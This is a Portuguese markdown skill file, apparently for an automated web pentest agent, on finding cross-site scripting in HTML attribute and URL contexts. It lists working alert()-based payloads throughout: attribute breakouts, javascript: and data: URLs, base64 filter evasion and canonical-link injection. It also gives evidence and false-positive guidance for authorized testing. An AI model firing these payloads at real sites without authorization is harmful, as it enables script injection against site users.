---
title: XSS — Contexto de atributo e de URL
tags: [xss, atributo, url, href, src, javascript, data-uri, accesskey]
upstream: xss-skills-material/XSS em Atributos HTML.md, xss-skills-material/XSS em URLs.md
---

# XSS — contexto de atributo e de URL

> Quando o input cai **dentro de uma tag** (não no corpo), o ataque é fechar o
> atributo e injetar outro. Se cair em `href`/`src`, o vetor é o esquema da URL.

## Quando usar

- O canário aparece como `value="xss93471"`, `href="...xss93471"`,
  `src="...xss93471"`, `title="..."`, `data-*="..."`.
- O input é usado para montar link, imagem, iframe ou parâmetro de navegação.

## 1. Fechar o atributo

Depende de como o atributo é delimitado. Descubra pelo HTML renderizado:

```html
<input value="USER">      → quebre com  ">
<input value='USER'>      → quebre com  '>
<input value=USER>        → quebre com espaço  (ex.: autofocus onfocus=...)
```

Payloads de quebra:

```html
"><script>alert(93471)</script>
'><script>alert(93471)</script>
"><img src=x onerror=alert(93471)>
```

Contexto comum:

| Onde | Payload de exemplo |
|---|---|
| `value` de `<input>` | `"><svg onload=alert(93471)>` |
| `href` de `<a>` | `javascript:alert(93471)` (requer clique) |
| `src` de `<img>` | `x" onerror="alert(93471)` |
| `src` de `<iframe>` | `javascript:alert(93471)` ou `data:text/html,...` |
| `title`/`alt` | `" onmouseover="alert(93471)` |

## 2. Injeção sem quebrar o atributo

Se as aspas estão escapadas mas o valor aceita conteúdo livre, use atributos que
disparam sozinhos ou com foco:

```html
<input type="hidden" accesskey="X" onclick="alert(93471)">
<a href="#" autofocus onfocus="alert(93471)"></a>
```

`accesskey` + `onclick` só dispara com combinação de teclas (interação);
`autofocus` + `onfocus` dispara no carregamento.

## 3. Vetores de URL (`href`, `src`, `action`)

### `javascript:`

```html
<a href="javascript:alert(93471)">clique</a>
<iframe src="javascript:alert(93471)"></iframe>
```

Requer clique (link) ou é bloqueado em alguns contextos (iframe moderno).

### `data:`

```html
<a href="data:text/html,<script>alert(93471)</script>">clique</a>
<iframe src="data:text/html,<script>alert(93471)</script>"></iframe>
```

Base64 quando o filtro procura `<script>`:

```bash
python3 - <<'EOF'
import base64
p = b"<script>alert(93471)</script>"
print("data:text/html;base64," + base64.b64encode(p).decode())
EOF
```

```html
<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCg5MzQ3MSk8L3NjcmlwdD4=">clique</a>
```

`data:` em `src` de `<img>` + `onerror` também funciona quando a imagem falha.

### URL refletida dentro de uma tag

Um caso frequente: a URL da página é inserida em `<link rel=canonical>` ou
`og:url`. Não há aspas escapadas? Injete um atributo novo, às vezes precisando
de `?` para não quebrar a URL:

```html
<link rel="canonical" href='https://target.com/?'accesskey='x'onclick='alert(93471)'/>
```

```
https://target.com/?%27accesskey=%27x%27onclick=%27alert(93471)
```

## 4. Foco automático com `id` + hash

Quando `onfocus` é permitido:

```html
<xss id=x onfocus=alert(93471) tabindex=1>#x
```

`tabindex` torna o elemento focável; o `#x` na URL foca o elemento com `id=x`.
Sem `tabindex`, o hash pode não funcionar.

## Evidência mínima (`record_finding`)

- `evidence`: o HTML **renderizado** com o atributo quebrado e o handler/tag
  injetado (não só a URL enviada).
- `control_evidence`: o mesmo parâmetro sem payload, mostrando o template
  original.
- `impact`: se exige clique, diga isso explicitamente (interação do usuário).

## Cobertura (`record_coverage`)

- `contexto-atributo` — qual delimitador (aspas duplas/simples/sem aspas)?
- `url-scheme` — `javascript:` / `data:` aceitos?
- `url-na-tag` — URL da página injetada em `href`/`canonical`?
- `foco-automatico` — `autofocus`/`#hash` funcionam?

## Falsos positivos e kill signals

- `javascript:` aceito no `href` mas o link nunca é clicável (elemento oculto,
  `pointer-events:none`) → impacto baixo; registre como tal.
- `src="javascript:..."` em `<img>`: navegadores modernos **não executam**.
- Valor refletido em `data-*` e lido por JS de forma segura (`textContent`).
- Aspas escapadas (`&quot;`) e nenhum atributo injetável → sem injeção.

## Orçamento e parada

- Teste o delimitador correto; não envie 10 payloads de aspas duplas se o
  atributo usa aspas simples.
- Um vetor de URL confirmado basta; não repita em todo link da página.
